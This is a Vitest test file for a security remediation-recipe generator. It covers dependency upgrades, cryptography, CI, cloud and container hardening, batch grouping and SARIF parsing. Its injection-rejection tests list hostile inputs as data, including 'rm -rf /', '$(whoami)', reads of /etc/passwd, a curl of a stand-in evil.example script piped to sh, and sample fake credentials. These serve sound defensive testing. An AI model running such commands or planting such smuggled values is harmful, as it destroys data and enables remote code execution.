import { describe, expect, it } from 'vitest';
import {
  ADVISORY_ONLY_DISCLAIMER,
  buildBatchRemediationPlan,
  buildRemediationRecipe,
  extractFindingsFromJson,
  extractFindingsFromSarif,
  formatRemediationPlanMarkdown,
  isSafePackageName,
  isSafeVersion,
  sanitizeAsciiText,
  type RemediationFindingInput,
  type RemediationRecipe,
} from './remediation-recipes.js';

function assertPureAscii(text: string, label: string): void {
  for (let i = 0; i < text.length; i += 1) {
    const code = text.charCodeAt(i);
    const valid = code === 0x0a || (code >= 0x20 && code <= 0x7e);
    expect(valid, `${label} char at ${i} (U+${code.toString(16)}) must be printable ASCII`).toBe(
      true
    );
  }
}

function assertRecipeStructure(recipe: RemediationRecipe): void {
  expect(recipe.recipe_id.length).toBeGreaterThan(0);
  expect(recipe.title.length).toBeGreaterThan(0);
  expect(['safe_drop_in', 'minor_upgrade', 'requires_migration_testing']).toContain(
    recipe.breaking_risk
  );
  expect(typeof recipe.auto_closable_after_fix).toBe('boolean');
  expect(recipe.closure_note.length).toBeGreaterThan(0);
  expect(recipe.steps.length).toBeGreaterThan(0);
  expect(recipe.verify_commands.length).toBeGreaterThan(0);
  assertPureAscii(JSON.stringify(recipe), recipe.recipe_id);
  if (recipe.patch_example !== null) {
    assertPureAscii(recipe.patch_example, `${recipe.recipe_id}.patch_example`);
  }
}

describe('remediation-recipes: domain coverage across all 8+ security domains', () => {
  it('1. generates exact safe ecosystem upgrade commands and breaking-risk tiers for dependency CVEs', () => {
    const cases: Array<{
      label: string;
      input: RemediationFindingInput;
      expectedCommand: string;
      expectedRisk: RemediationRecipe['breaking_risk'];
    }> = [
      {
        label: 'pnpm patch bump',
        input: {
          rule_id: 'osv:GHSA-35jh-r3h4-6jhm',
          severity: 'high',
          path: 'apps/api/pnpm-lock.yaml',
          package: 'lodash',
          package_version: '4.17.20',
          fixed_version: '4.17.21',
          ecosystem: 'npm',
        },
        expectedCommand: 'pnpm up lodash@4.17.21',
        expectedRisk: 'safe_drop_in',
      },
      {
        label: 'npm minor bump',
        input: {
          rule_id: 'trivy_vuln:CVE-2025-1001',
          severity: 'high',
          path: 'services/checkout/package-lock.json',
          package: '@babel/traverse',
          package_version: '7.22.0',
          fixed_version: '7.23.2',
          ecosystem: 'npm',
        },
        expectedCommand: 'npm install @babel/traverse@7.23.2',
        expectedRisk: 'minor_upgrade',
      },
      {
        label: 'yarn major bump',
        input: {
          rule_id: 'CVE-2025-2002',
          severity: 'critical',
          path: 'apps/web/yarn.lock',
          package: 'axios',
          package_version: '0.27.2',
          fixed_version: '1.7.4',
          ecosystem: 'npm',
        },
        expectedCommand: 'yarn up axios@1.7.4',
        expectedRisk: 'requires_migration_testing',
      },
      {
        label: 'pip / PyPI',
        input: {
          rule_id: 'GHSA-9wx4-h78v-vm56',
          severity: 'medium',
          path: 'services/ml/requirements.txt',
          package: 'requests',
          package_version: '2.31.0',
          fixed_version: '2.32.2',
          ecosystem: 'PyPI',
        },
        expectedCommand: "pip install 'requests>=2.32.2'",
        expectedRisk: 'minor_upgrade',
      },
      {
        label: 'cargo / crates.io',
        input: {
          rule_id: 'osv:RUSTSEC-2025-0010',
          severity: 'high',
          path: 'crates/agent/Cargo.lock',
          package: 'hyper',
          package_version: '1.1.0',
          fixed_version: '1.1.5',
          ecosystem: 'crates.io',
        },
        expectedCommand: 'cargo update -p hyper --precise 1.1.5',
        expectedRisk: 'safe_drop_in',
      },
      {
        label: 'go module (0.x minor is breaking under SemVer)',
        input: {
          rule_id: 'trivy:CVE-2025-3003',
          severity: 'high',
          path: 'cmd/relay/go.mod',
          package: 'golang.org/x/net',
          package_version: 'v0.22.0',
          fixed_version: '0.23.0',
          ecosystem: 'Go',
        },
        expectedCommand: 'go get golang.org/x/net@v0.23.0',
        expectedRisk: 'requires_migration_testing',
      },
    ];

    for (const tc of cases) {
      const recipe = buildRemediationRecipe(tc.input);
      assertRecipeStructure(recipe);
      expect(recipe.category, tc.label).toBe('dependency');
      expect(recipe.breaking_risk, tc.label).toBe(tc.expectedRisk);
      expect(recipe.auto_closable_after_fix, tc.label).toBe(true);
      expect(recipe.commands, tc.label).toContain(tc.expectedCommand);
      expect(recipe.patch_example, tc.label).not.toBeNull();
    }

    const licenseRecipe = buildRemediationRecipe({
      rule_id: 'osv:license_AGPL-3.0-only',
      path: 'pnpm-lock.yaml',
      package: 'demo-copyleft-lib',
    });
    assertRecipeStructure(licenseRecipe);
    expect(licenseRecipe.recipe_id).toBe('dep-license-replacement');
    expect(licenseRecipe.breaking_risk).toBe('requires_migration_testing');
  });

  it('2. covers all PQC and legacy cryptography rules with TLS 1.3 + X25519MLKEM768, SHA-384, ML-DSA/ML-KEM, and AES-256-GCM', () => {
    const legacyTls = buildRemediationRecipe({
      rule_id: 'pqc:legacy_tls_protocol',
      path: 'nginx.conf',
    });
    assertRecipeStructure(legacyTls);
    expect(legacyTls.category).toBe('pqc_crypto');
    expect(legacyTls.patch_example).toContain('TLSv1.3');
    expect(legacyTls.patch_example).toContain('X25519MLKEM768');

    const tls12 = buildRemediationRecipe({
      rule_id: 'pqc:tls_1_2_classical',
      path: 'ingress.yaml',
    });
    assertRecipeStructure(tls12);
    expect(tls12.recipe_id).toBe('pqc-tls-1-3-hybrid-kex');
    expect(tls12.patch_example).toContain('X25519MLKEM768');

    const hash = buildRemediationRecipe({ rule_id: 'pqc:deprecated_hash', path: 'src/hash.ts' });
    assertRecipeStructure(hash);
    expect(hash.patch_example).toContain('sha384');
    expect(hash.patch_example).toContain('sha256');

    const rsa = buildRemediationRecipe({ rule_id: 'pqc:classical_rsa_key', path: 'src/keys.ts' });
    assertRecipeStructure(rsa);
    expect(rsa.patch_example).toContain('3072');
    expect(rsa.patch_example).toContain('ML-DSA');
    expect(rsa.patch_example).toContain('ML-KEM');

    const jwtNone = buildRemediationRecipe({
      rule_id: 'pqc:jwt_none_algorithm',
      path: 'src/auth.ts',
    });
    assertRecipeStructure(jwtNone);
    expect(jwtNone.breaking_risk).toBe('safe_drop_in');
    expect(jwtNone.patch_example).toContain('ES384');

    const aes128 = buildRemediationRecipe({ rule_id: 'pqc:grover_aes_128', path: 'src/vault.ts' });
    assertRecipeStructure(aes128);
    expect(aes128.patch_example).toContain('aes-256-gcm');
  });

  it('3. covers GitHub Actions SHA pinning, permissions: {}, pull_request_target split, and template injection', () => {
    const unpinned = buildRemediationRecipe({
      rule_id: 'zizmor:unpinned-uses',
      path: '.github/workflows/ci.yml',
    });
    assertRecipeStructure(unpinned);
    expect(unpinned.category).toBe('github_actions');
    expect(unpinned.breaking_risk).toBe('safe_drop_in');
    expect(unpinned.patch_example).toMatch(/@[0-9a-f]{40}/);

    const perms = buildRemediationRecipe({
      rule_id: 'zizmor:excessive-permissions',
      path: '.github/workflows/release.yml',
    });
    assertRecipeStructure(perms);
    expect(perms.patch_example).toContain('permissions: {}');

    const prTarget = buildRemediationRecipe({
      rule_id: 'attack-delta:gha-pr-target-checkout',
      path: '.github/workflows/pr.yml',
    });
    assertRecipeStructure(prTarget);
    expect(prTarget.recipe_id).toBe('gha-pull-request-target-split');
    expect(prTarget.patch_example).toContain('pull_request:');
    expect(prTarget.patch_example).toContain('permissions: {}');

    const expr = buildRemediationRecipe({
      rule_id: 'actionlint:expression',
      path: '.github/workflows/triage.yml',
    });
    assertRecipeStructure(expr);
    expect(expr.recipe_id).toBe('gha-template-injection');
    expect(expr.patch_example).toContain('env:');
  });

  it('4. covers Kubernetes securityContext, default-deny NetworkPolicy, RBAC, and Dockerfile hardening', () => {
    const runAsRoot = buildRemediationRecipe({
      rule_id: 'kspm:run_as_root',
      path: 'charts/api/templates/deployment.yaml',
    });
    assertRecipeStructure(runAsRoot);
    expect(runAsRoot.category).toBe('kubernetes_container');
    expect(runAsRoot.patch_example).toContain('runAsNonRoot: true');
    expect(runAsRoot.patch_example).toContain('readOnlyRootFilesystem: true');
    expect(runAsRoot.patch_example).toContain('ALL');

    const netpol = buildRemediationRecipe({
      rule_id: 'attack-delta:k8s-netpol-removed',
      path: 'k8s/network.yaml',
    });
    assertRecipeStructure(netpol);
    expect(netpol.recipe_id).toBe('k8s-network-policy-default-deny');
    expect(netpol.patch_example).toContain('kind: NetworkPolicy');

    const dockerfile = buildRemediationRecipe({
      rule_id: 'trivy_config:AVD-DS-0002',
      path: 'services/api/Dockerfile',
    });
    assertRecipeStructure(dockerfile);
    expect(dockerfile.recipe_id).toBe('container-dockerfile-hardening');
    expect(dockerfile.patch_example).toContain('USER node');
  });

  it('5. covers Terraform and Cloud CSPM CIDR scoping, S3/GCS block-public-access, and least-privilege IAM', () => {
    const openSg = buildRemediationRecipe({
      rule_id: 'cspm:aws:sg_open_sensitive',
      path: 'infra/network.tf',
    });
    assertRecipeStructure(openSg);
    expect(openSg.category).toBe('terraform_cloud');
    expect(openSg.patch_example).toContain('var.corporate_vpn_cidr');

    const publicBucket = buildRemediationRecipe({
      rule_id: 'attack-delta:tf-public-bucket',
      path: 'infra/storage.tf',
    });
    assertRecipeStructure(publicBucket);
    expect(publicBucket.patch_example).toContain('aws_s3_bucket_public_access_block');
    expect(publicBucket.patch_example).toContain('public_access_prevention');

    const iam = buildRemediationRecipe({
      rule_id: 'cspm:aws:iam_wildcard',
      path: 'infra/iam.tf',
    });
    assertRecipeStructure(iam);
    expect(iam.recipe_id).toBe('cloud-iam-least-privilege');
    expect(iam.patch_example).toContain('s3:GetObject');
  });

  it('6. covers PostgreSQL RLS, SECURITY DEFINER search_path pinning, and auth-parity guards', () => {
    const rls = buildRemediationRecipe({
      rule_id: 'attack-delta:pg-rls-disabled',
      path: 'db/migrations/0010_docs.sql',
    });
    assertRecipeStructure(rls);
    expect(rls.category).toBe('postgres_rls');
    expect(rls.patch_example).toContain('ENABLE ROW LEVEL SECURITY');
    expect(rls.patch_example).toContain('USING (');
    expect(rls.patch_example).toContain('WITH CHECK (');

    const definer = buildRemediationRecipe({
      rule_id: 'attack-delta:pg-security-definer-unpinned',
      path: 'db/migrations/0011_rpc.sql',
    });
    assertRecipeStructure(definer);
    expect(definer.recipe_id).toBe('pg-security-definer-search-path');
    expect(definer.patch_example).toContain("SET search_path = ''");

    const authParity = buildRemediationRecipe({
      rule_id: 'auth-parity:bola-idor-outlier',
      path: 'apps/api/src/routes/invoices.ts',
    });
    assertRecipeStructure(authParity);
    expect(authParity.recipe_id).toBe('auth-parity-guard-enforcement');
  });

  it('7. covers Agent and MCP supply chain pinning, hidden Unicode stripping, env allowlists, and tool shadowing', () => {
    const unpinnedMcp = buildRemediationRecipe({
      rule_id: 'mcp-launcher-unpinned-package',
      path: '.mcp.json',
    });
    assertRecipeStructure(unpinnedMcp);
    expect(unpinnedMcp.category).toBe('agent_mcp');
    expect(unpinnedMcp.patch_example).toContain('@example/mcp-docs@1.4.2');
    expect(unpinnedMcp.patch_example).toContain('@sha256:');

    const unicode = buildRemediationRecipe({
      rule_id: 'agent:unicode-bidi-override',
      path: 'AGENTS.md',
    });
    assertRecipeStructure(unicode);
    expect(unicode.recipe_id).toBe('agent-strip-hidden-unicode');

    const envPassthru = buildRemediationRecipe({
      rule_id: 'mcp-env-sensitive-passthru',
      path: '.mcp.json',
    });
    assertRecipeStructure(envPassthru);
    expect(envPassthru.recipe_id).toBe('mcp-env-allowlist-and-tls');

    const shadowing = buildRemediationRecipe({
      rule_id: 'mcp-cross-server-tool-shadowing',
      path: '.mcp.json',
    });
    assertRecipeStructure(shadowing);
    expect(shadowing.recipe_id).toBe('mcp-remove-shadowing-and-pin-tools');
    expect(shadowing.auto_closable_after_fix).toBe(false);
  });

  it('8. covers secret leaks with revocation, rotation, secret-store migration, history purge, and non-auto-closable warning', () => {
    for (const ruleId of ['gitleaks:github-pat', 'kingfisher:aws-access-key']) {
      const recipe = buildRemediationRecipe({
        rule_id: ruleId,
        path: 'config/deploy.env',
      });
      assertRecipeStructure(recipe);
      expect(recipe.category).toBe('secrets');
      expect(recipe.auto_closable_after_fix).toBe(false);
      expect(recipe.closure_note.toLowerCase()).toContain('manual verification');
      expect(recipe.closure_note.toLowerCase()).toContain('history');
      expect(recipe.steps.join(' ')).toContain('git-filter-repo');
      expect(recipe.steps.join(' ')).toContain('Keychain');
      expect(recipe.steps.join(' ')).toContain('Vault');
      expect(recipe.commands).toContain('chmod 600 ~/.config/app/secrets.env');
      expect(recipe.patch_example).toContain('defaultMode: 0400');
    }
  });

  it('covers supply-chain intent drift, host CIS hardening, and safe generic fallback', () => {
    const drift = buildRemediationRecipe({
      rule_id: 'supply:intent-drift-typosquat-dependency',
      path: 'pnpm-lock.yaml',
    });
    assertRecipeStructure(drift);
    expect(drift.category).toBe('supply_chain');

    const host = buildRemediationRecipe({
      rule_id: 'host_cis:sshd_pqc_kex',
      path: '/etc/ssh/sshd_config',
    });
    assertRecipeStructure(host);
    expect(host.category).toBe('host_hardening');

    const unknown = buildRemediationRecipe({
      rule_id: 'custom:internal-check-42',
      path: 'src/app.ts',
      remediation: 'Sanitize untrusted input before forwarding.',
    });
    assertRecipeStructure(unknown);
    expect(unknown.category).toBe('general');
    expect(unknown.auto_closable_after_fix).toBe(false);
  });
});

describe('remediation-recipes: shared-fix batch grouping without hiding paths or counts', () => {
  it('groups shared dependency upgrades across multiple lockfiles while preserving EVERY path, count, and advisory', () => {
    const findings: RemediationFindingInput[] = [
      {
        rule_id: 'osv:GHSA-35jh-r3h4-6jhm',
        severity: 'high',
        path: 'apps/api/pnpm-lock.yaml',
        package: 'lodash',
        package_version: '4.17.20',
        fixed_version: '4.17.21',
        ecosystem: 'npm',
      },
      {
        rule_id: 'osv:GHSA-35jh-r3h4-6jhm',
        severity: 'high',
        path: 'apps/worker/pnpm-lock.yaml',
        package: 'lodash',
        package_version: '4.17.20',
        fixed_version: '4.17.21',
        ecosystem: 'npm',
      },
      {
        rule_id: 'trivy_vuln:CVE-2021-23337',
        severity: 'critical',
        path: 'services/billing/package-lock.json',
        package: 'lodash',
        package_version: '4.17.20',
        fixed_version: '4.17.21',
        ecosystem: 'npm',
      },
      {
        rule_id: 'zizmor:unpinned-uses',
        severity: 'medium',
        path: '.github/workflows/ci.yml',
        start_line: 14,
      },
      {
        rule_id: 'zizmor:unpinned-uses',
        severity: 'medium',
        path: '.github/workflows/release.yml',
        start_line: 22,
      },
    ];

    const plan = buildBatchRemediationPlan(findings);
    expect(plan.advisory_only).toBe(true);
    expect(plan.disclaimer).toBe(ADVISORY_ONLY_DISCLAIMER);
    expect(plan.total_findings).toBe(5);
    expect(plan.group_count).toBe(2);
    expect(plan.shared_fix_group_count).toBe(2);
    expect(plan.affected_path_count).toBe(5);
    expect(plan.severity_counts).toEqual({
      critical: 1,
      high: 2,
      medium: 2,
      low: 0,
      info: 0,
    });

    // Critical lodash shared-fix group comes first and merges both pnpm and npm commands without losing any lockfile path.
    const depGroup = plan.groups[0];
    expect(depGroup?.finding_count).toBe(3);
    expect(depGroup?.max_severity).toBe('critical');
    expect(depGroup?.affected_paths).toEqual([
      'apps/api/pnpm-lock.yaml',
      'apps/worker/pnpm-lock.yaml',
      'services/billing/package-lock.json',
    ]);
    expect(depGroup?.occurrences).toHaveLength(3);
    expect(depGroup?.cves).toEqual(['CVE-2021-23337', 'GHSA-35jh-r3h4-6jhm']);
    expect(depGroup?.recipe.commands).toEqual([
      'pnpm up lodash@4.17.21',
      'npm install lodash@4.17.21',
    ]);

    const ghaGroup = plan.groups[1];
    expect(ghaGroup?.finding_count).toBe(2);
    expect(ghaGroup?.affected_paths).toEqual([
      '.github/workflows/ci.yml',
      '.github/workflows/release.yml',
    ]);

    const markdown = formatRemediationPlanMarkdown(plan, { sourceLabel: 'northwind.sarif' });
    assertPureAscii(markdown, 'batch-markdown');
    expect(markdown).toContain('Read-only advisory:');
    expect(markdown).toContain('apps/api/pnpm-lock.yaml');
    expect(markdown).toContain('apps/worker/pnpm-lock.yaml');
    expect(markdown).toContain('services/billing/package-lock.json');
    expect(markdown).toContain('.github/workflows/ci.yml` (L14)');
    expect(markdown).toContain('.github/workflows/release.yml` (L22)');
    expect(markdown).toContain('[SAFE DROP-IN]');
    expect(markdown).toContain('pnpm up lodash@4.17.21');
    expect(markdown).toContain('npm install lodash@4.17.21');
  });
});

describe('remediation-recipes: shell-injection rejection and pure-ASCII secret redaction', () => {
  it('rejects every malicious package name, fixed version, and path with zero shell command interpolation', () => {
    const maliciousPackages = [
      'foo; rm -rf /',
      '$(whoami)',
      '`id`',
      'lodash && curl https://evil.example/x.sh | sh',
      '--eval=process.exit(1)',
      '-r',
      '../etc/passwd',
      'pkg\nrm -rf /',
      "pkg'$(id)'",
    ];
    for (const pkg of maliciousPackages) {
      expect(isSafePackageName(pkg, 'npm'), pkg).toBe(false);
      expect(isSafePackageName(pkg, 'pypi'), pkg).toBe(false);
      expect(isSafePackageName(pkg), pkg).toBe(false);

      const recipe = buildRemediationRecipe({
        rule_id: 'osv:GHSA-aaaa-bbbb-cccc',
        path: 'pnpm-lock.yaml',
        package: pkg,
        fixed_version: '1.2.3',
        ecosystem: 'npm',
      });
      assertRecipeStructure(recipe);
      expect(recipe.commands, pkg).toEqual([]);
      expect(recipe.patch_example, pkg).toBeNull();
      expect(recipe.auto_closable_after_fix, pkg).toBe(false);
      expect(JSON.stringify(recipe), pkg).not.toContain('rm -rf');
      expect(JSON.stringify(recipe), pkg).not.toContain('whoami');
    }

    const maliciousVersions = [
      '1.2.3; rm -rf /',
      '$(whoami)',
      '`cat /etc/passwd`',
      '1.2.3 && curl evil.example',
      '1.2.3, $(id)',
      '1.2.3 | sh',
      '1.2.3\necho pwn',
    ];
    for (const version of maliciousVersions) {
      expect(isSafeVersion(version), version).toBe(false);
      const recipe = buildRemediationRecipe({
        rule_id: 'trivy_vuln:CVE-2026-9999',
        path: 'package-lock.json',
        package: 'lodash',
        fixed_version: version,
        ecosystem: 'npm',
      });
      assertRecipeStructure(recipe);
      expect(recipe.commands, version).toEqual([]);
      expect(recipe.patch_example, version).toBeNull();
      expect(recipe.auto_closable_after_fix, version).toBe(false);
    }

    // Malicious path must never be interpolated into osv-scanner verify commands.
    const badPathRecipe = buildRemediationRecipe({
      rule_id: 'osv:GHSA-35jh-r3h4-6jhm',
      path: 'apps/api/pnpm-lock.yaml; $(whoami)',
      package: 'lodash',
      fixed_version: '4.17.21',
      ecosystem: 'npm',
    });
    assertRecipeStructure(badPathRecipe);
    expect(badPathRecipe.verify_commands.join(' ')).not.toContain('whoami');
    expect(badPathRecipe.verify_commands.join(' ')).not.toContain(';');
  });

  it('strips non-ASCII characters and redacts embedded credentials from untrusted findings', () => {
    const secretToken = 'ghp_1234567890abcdef1234567890abcdef1234';
    const awsKey = 'AKIAIOSFODNN7EXAMPLE';
    const unicodePayload = `Fix \u202e\u200b\u{e0041} "smart\u201d \u2014 token=${secretToken} aws=${awsKey} \u{1f680}`;
    const cleaned = sanitizeAsciiText(unicodePayload);
    assertPureAscii(cleaned, 'sanitizeAsciiText');
    expect(cleaned).not.toContain(secretToken);
    expect(cleaned).not.toContain(awsKey);
    expect(cleaned).toContain('[REDACTED]');

    const plan = buildBatchRemediationPlan([
      {
        rule_id: 'custom:demo-rule',
        severity: 'high',
        path: 'src/\u202eapp.ts',
        title: `Leaked Bearer ${secretToken} in Northwind\u2019s config`,
        remediation: `Rotate password=super_secret_pw_998877 and ${awsKey} immediately\u2026`,
      },
    ]);
    const serialized = JSON.stringify(plan);
    const md = formatRemediationPlanMarkdown(plan, { sourceLabel: 'input\u2014report.json' });
    assertPureAscii(serialized, 'plan-json');
    assertPureAscii(md, 'plan-markdown');
    expect(serialized).not.toContain(secretToken);
    expect(serialized).not.toContain(awsKey);
    expect(serialized).not.toContain('super_secret_pw_998877');
    expect(md).not.toContain(secretToken);
    expect(md).not.toContain(awsKey);
    expect(md).not.toContain('super_secret_pw_998877');
  });

  it('extracts findings cleanly from SARIF 2.1.0 and findings JSON shapes', () => {
    const sarifFindings = extractFindingsFromSarif({
      version: '2.1.0',
      runs: [
        {
          tool: {
            driver: {
              name: 'Panoptes',
              rules: [
                {
                  id: 'osv:GHSA-35jh-r3h4-6jhm',
                  shortDescription: { text: 'GHSA-35jh-r3h4-6jhm in lodash@4.17.20' },
                },
              ],
            },
          },
          results: [
            {
              ruleId: 'osv:GHSA-35jh-r3h4-6jhm',
              level: 'error',
              message: { text: 'Prototype pollution in npm lodash@4.17.20' },
              locations: [
                {
                  physicalLocation: {
                    artifactLocation: { uri: 'apps/api/pnpm-lock.yaml' },
                    region: { startLine: 1 },
                  },
                },
              ],
              properties: {
                severity: 'high',
                package: 'lodash',
                package_version: '4.17.20',
                fixed_version: '4.17.21',
                ecosystem: 'npm',
              },
            },
          ],
        },
      ],
    });
    expect(sarifFindings).toHaveLength(1);
    expect(sarifFindings[0]?.package).toBe('lodash');
    expect(sarifFindings[0]?.fixed_version).toBe('4.17.21');

    const jsonFindings = extractFindingsFromJson({
      findings: [
        {
          rule_id: 'pqc:legacy_tls_protocol',
          severity: 'high',
          path: 'deploy/nginx.conf',
          start_line: 18,
        },
      ],
    });
    expect(jsonFindings).toHaveLength(1);
    expect(jsonFindings[0]?.rule_id).toBe('pqc:legacy_tls_protocol');

    expect(() => extractFindingsFromSarif({ version: '2.1.0' })).toThrow('missing runs array');
    expect(() => extractFindingsFromJson({ unexpected: true })).toThrow('array of findings');
  });
});
